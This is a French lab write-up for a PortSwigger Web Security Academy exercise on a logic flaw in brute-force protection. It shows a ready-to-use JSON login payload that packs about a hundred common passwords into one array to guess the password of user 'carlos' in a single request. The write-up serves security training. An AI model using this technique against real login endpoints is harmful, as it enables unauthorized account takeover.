---
icon: key
---

# Protection cassée : plusieurs identifiants par requête

### Broken brute-force protection, multiple credentials per request

{% embed url="https://portswigger.net/web-security/authentication/password-based/lab-broken-brute-force-protection-multiple-credentials-per-request" %}

Ce laboratoire présente une faille logique dans le mécanisme de protection contre les attaques par force brute.\
L’objectif est de **retrouver le mot de passe de l’utilisateur Carlos** et d’accéder à sa page **My account**.

* **Utilisateur cible** : `carlos`
* **Liste de mots de passe candidats** : fournie par le laboratoire
* **Point d’entrée** : formulaire de connexion

{% embed url="https://portswigger.net/web-security/authentication/auth-lab-passwords" %}

<figure><img src="../../.gitbook/assets/{23642F1A-A776-47A6-AC12-BC43655196BC}.png" alt=""><figcaption></figcaption></figure>

**Observation du fonctionnement**

Lors de l’analyse du formulaire de connexion, on constate que la requête envoyée au serveur est au format **JSON**, avec les champs suivants :

```json
{
    "username":"carlos",
    "password":"password"
}
```

La protection anti-bruteforce semble reposer sur le nombre de **requêtes HTTP** envoyées, et non sur le nombre de **tentatives de mots de passe réellement testées**.

**Exploitation de la faille logique**

Au lieu d’envoyer une requête par mot de passe, il est possible de transmettre **plusieurs mots de passe dans une seule requête**, en utilisant un tableau JSON pour le champ `password`.

{% code overflow="wrap" %}
```json
{
  "username": "carlos",
  "password": ["123456","password","12345678","qwerty","123456789","12345","1234","111111","1234567","dragon","123123","baseball","abc123","football","monkey","letmein","shadow","master","666666","qwertyuiop","123321","mustang","1234567890","michael","654321","superman","1qaz2wsx","7777777","121212","000000","qazwsx","123qwe","killer","trustno1","jordan","jennifer","zxcvbnm","asdfgh","hunter","buster","soccer","harley","batman","andrew","tigger","sunshine","iloveyou","2000","charlie","robert","thomas","hockey","ranger","daniel","starwars","klaster","112233","george","computer","michelle","jessica","pepper","1111","zxcvbn","555555","11111111","131313","freedom","777777","pass","maggie","159753","aaaaaa","ginger","princess","joshua","cheese","amanda","summer","love","ashley","nicole","chelsea","biteme","matthew","access","yankees","987654321","dallas","austin","thunder","taylor","matrix","mobilemail","mom","monitor","monitoring","montana","moon","moscow"]
}
```
{% endcode %}

Le serveur **accepte la requête** et teste l’ensemble des mots de passe contenus dans le tableau, **sans déclencher de mécanisme de blocage**.

<figure><img src="../../.gitbook/assets/{98F12D38-6A42-458B-93B0-ED4D46A781AA}.png" alt=""><figcaption></figcaption></figure>
